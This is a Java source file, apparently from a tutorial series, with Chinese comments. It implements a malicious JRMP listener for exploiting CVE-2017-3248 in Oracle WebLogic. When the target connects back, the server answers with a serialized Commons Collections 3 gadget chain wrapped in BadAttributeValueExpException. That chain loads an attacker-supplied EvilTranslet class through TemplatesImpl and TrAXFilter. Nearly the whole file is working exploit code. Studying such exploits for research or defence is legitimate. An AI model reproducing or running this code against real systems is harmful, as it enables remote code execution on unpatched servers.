import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TrAXFilter;
import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InstantiateTransformer;
import org.apache.commons.collections.map.LazyMap;
import sun.rmi.transport.TransportConstants;

import javax.management.BadAttributeValueExpException;
import javax.xml.transform.Templates;
import java.io.BufferedInputStream;
import java.io.BufferedOutputStream;
import java.io.DataInputStream;
import java.io.DataOutputStream;
import java.io.FileInputStream;
import java.io.IOException;
import java.io.ObjectInputStream;
import java.io.ObjectOutputStream;
import java.io.ObjectStreamClass;
import java.lang.annotation.Retention;
import java.lang.reflect.Constructor;
import java.lang.reflect.Field;
import java.lang.reflect.InvocationHandler;
import java.lang.reflect.Proxy;
import java.net.ServerSocket;
import java.net.Socket;
import java.rmi.server.ObjID;
import java.rmi.server.UID;
import java.util.HashMap;
import java.util.Map;

public class Cve20173248JRMPServer {
    public static void main(String[] args) throws Exception {
        int port = args.length > 0 ? Integer.parseInt(args[0]) : 1099;
        String transletClass = args.length > 1 ? args[1] : "../EvilTranslet.class";

        // 1. 构造第二阶段 CC3 对象图，封装在 buildCc3Payload 中。
        Object cc3Payload = buildCc3Payload(transletClass);

        // 2. 启动 JRMP 服务，等待 WebLogic 根据第一阶段远程引用回连。
        ServerSocket serverSocket = new ServerSocket(port);
        System.out.println("JRMP 服务启动，监听端口：" + port);

        while (true) {
            Socket socket = serverSocket.accept();
            System.out.println("JRMP 连接来自：" + socket.getRemoteSocketAddress());
            // 3. 处理 WebLogic 发来的 JRMP 请求，返回 CC3 对象图。
            try {
                handleConnection(socket, cc3Payload);
            } catch (Exception e) {
                e.printStackTrace();
            } finally {
                socket.close();
            }
        }
    }

    private static void handleConnection(Socket socket, Object payload) throws Exception {
        // 3.1 读取 WebLogic 发来的 JRMP 请求头。
        BufferedInputStream inputStream = new BufferedInputStream(socket.getInputStream());
        DataInputStream dataInputStream = new DataInputStream(inputStream);

        int magic = dataInputStream.readInt();
        short version = dataInputStream.readShort();

        // 3.2 检查是否为 JRMP 请求头，TransportConstants 是 JRMP 协议的常量。
        if (magic != TransportConstants.Magic || version != TransportConstants.Version) {
            throw new IOException("不是 JRMP 请求头");
        }
        // 我们可以打印出 JRMP 请求头的 magic 和 version 看看。
        System.out.println("收到 JRMP 请求头，magic：" + magic + " version：" + version);

        // 3.3 处理 JRMP 协议类型，创建响应流，用于发送协议确认和响应体。
        BufferedOutputStream socketOutput = new BufferedOutputStream(socket.getOutputStream());
        DataOutputStream dataOutputStream = new DataOutputStream(socketOutput);

        // 3.4 获取协议类型，建立 JRMP 连接。
        byte protocol = dataInputStream.readByte();
        if (protocol == TransportConstants.StreamProtocol) {
            System.out.println("JRMP 协议类型：" + protocol);
            // 根据协议类型，返回确认响应给 WebLogic，建立 JRMP 连接。
            dataOutputStream.writeByte(TransportConstants.ProtocolAck);
            dataOutputStream.writeUTF(socket.getInetAddress().getHostAddress());
            dataOutputStream.writeInt(socket.getPort());
            dataOutputStream.flush();

            dataInputStream.readUTF();
            dataInputStream.readInt();
        } else if (protocol != TransportConstants.SingleOpProtocol) {
            throw new IOException("不支持的 JRMP 协议类型");
        } else {
            System.out.println("JRMP 协议类型：" + protocol);
        }

        // 3.5 获取 WebLogic 请求的操作类型。
        int operation = dataInputStream.read();
        if (operation != TransportConstants.Call) {
            throw new IOException("不支持的 JRMP 操作");
        }
        System.out.println("JRMP 操作：" + operation);

        // 3.6 读取这次 RMI/DGC 调用中的 ObjID 等必要字段。
        readCall(dataInputStream);

        // 3.7 按 JRMP 格式返回响应，响应体中放入 CC3 对象图。
        writePayload(dataOutputStream, payload);
        dataOutputStream.flush();
        System.out.println("发送第二阶段 payload");
    }

    // 读取 WebLogic 发来的 RMI/DGC 调用，只保留后面写返回包需要的字段。
    private static void readCall(DataInputStream inputStream) throws Exception {
        ObjectInputStream objectInputStream = new ObjectInputStream(inputStream) {
            // 3.6.1 只读取 ObjID 等必要字段，避免反序列化其他对象导致被反制。
            @Override
            protected Class<?> resolveClass(ObjectStreamClass desc)
                throws IOException, ClassNotFoundException {
                if ("[Ljava.rmi.server.ObjID;".equals(desc.getName())) {
                    return ObjID[].class;
                }
                if ("java.rmi.server.ObjID".equals(desc.getName())) {
                    return ObjID.class;
                }
                if ("java.rmi.server.UID".equals(desc.getName())) {
                    return UID.class;
                }
                throw new IOException("unexpected class in JRMP call: "
                            + desc.getName());
                }
        };

        ObjID objectId = ObjID.read(objectInputStream);

        // 3.6.2 检查是否为 DGC 调用，如果是就读掉后续字段，保证后面能正常写返回包。
        if (objectId.hashCode() == 2) {
            System.out.println("JRMP 调用目标： DGC 请求");
            objectInputStream.readInt();
            objectInputStream.readLong();
            objectInputStream.readObject();
        } else {
            System.out.println("JRMP 调用目标：" + objectId);
        }
    }

    private static void writePayload(DataOutputStream output, Object payload)
            throws Exception {
        System.out.println("发送 JRMP 返回 payload");
        // 3.7.1 写入 JRMP 返回标记，表示后面是一次调用结果。
        output.writeByte(TransportConstants.Return);

        // 3.7.2 使用 RMI 专用输出流，把第二阶段对象写成 WebLogic 能读取的返回格式。
        ObjectOutputStream objectOutput = new MarshalOutputStream(output);

        // 3.7.3 写入 RMI 返回类型，ExceptionalReturn 表示后面是一个异常对象。
        objectOutput.writeByte(TransportConstants.ExceptionalReturn);
        // 3.7.4 写入 RMI 返回包需要的唯一编号。
        new UID().write(objectOutput);

        // 3.7.5 创建异常对象外壳，把 CC3 对象图放进 val 字段。
        BadAttributeValueExpException exception = new BadAttributeValueExpException(null);
        setField(exception, "val", payload);
        // 3.7.6 写入 JRMP 响应体。
        objectOutput.writeObject(exception);
        objectOutput.flush();
    }

    // 按 RMI 需要的格式写对象输出流。
    private static final class MarshalOutputStream extends ObjectOutputStream {
        private MarshalOutputStream(DataOutputStream output)
                throws IOException {
            super(output);
        }

        @Override
        protected void annotateClass(Class<?> clazz) throws IOException {
            // 目标本地已有 Gadget 类，不需要告诉它从远程 URL 加载类。
            writeObject(null);
        }

        @Override
        protected void annotateProxyClass(Class<?> clazz) throws IOException {
            // 动态代理类也按同样规则写 RMI 类加载信息。
            annotateClass(clazz);
        }
    }

    // 构造 CC3 对象图，逻辑与上篇 CVE-2015-4852 中的 CC3 构造基本相同。
    private static Object buildCc3Payload(String transletClass)
            throws Exception {
        byte[] bytecode = readBytes(transletClass);

        // TemplatesImpl 保存 EvilTranslet.class 的字节码。
        TemplatesImpl templates = new TemplatesImpl();
        setField(templates, "_bytecodes", new byte[][]{bytecode});
        setField(templates, "_name", "CVE20173248");
        setField(templates, "_tfactory", new TransformerFactoryImpl());

        // 创建 TrAXFilter 时，会调用 templates.newTransformer()，从而加载 EvilTranslet。
        Transformer[] realTransformers = new Transformer[]{
                new ConstantTransformer(TrAXFilter.class),
                new InstantiateTransformer(
                        new Class[]{Templates.class},
                        new Object[]{templates}
                )
        };

        Transformer chain = new ChainedTransformer(
                new Transformer[]{new ConstantTransformer(1)}
        );

        Map lazyMap = LazyMap.decorate(new HashMap(), chain);

        Constructor<?> handlerConstructor = Class.forName(
                "sun.reflect.annotation.AnnotationInvocationHandler"
        ).getDeclaredConstructor(Class.class, Map.class);
        handlerConstructor.setAccessible(true);

        InvocationHandler innerHandler =
                (InvocationHandler) handlerConstructor.newInstance(
                        Retention.class, lazyMap
                );

        Map proxy = (Map) Proxy.newProxyInstance(
                Cve20173248JRMPServer.class.getClassLoader(),
                new Class[]{Map.class},
                innerHandler
        );

        Object outerHandler = handlerConstructor.newInstance(
                Retention.class, proxy
        );

        // 最后再把真实 transformer 放回去，避免构造阶段提前触发。
        setField(chain, "iTransformers", realTransformers);
        return outerHandler;
    }

    // 读取文件内容，用于加载 CC3 对象图。
    private static byte[] readBytes(String path) throws IOException {
        FileInputStream inputStream = new FileInputStream(path);
        try {
            byte[] data = new byte[inputStream.available()];
            int read = inputStream.read(data);
            if (read != data.length) {
                throw new IOException("unable to read full file: " + path);
            }
            return data;
        } finally {
            inputStream.close();
        }
    }

    // 设置对象的私有字段值，用于构造 CC3 对象图。
    private static void setField(Object target, String name, Object value)
            throws Exception {
        Field field = target.getClass().getDeclaredField(name);
        field.setAccessible(true);
        field.set(target, value);
    }
}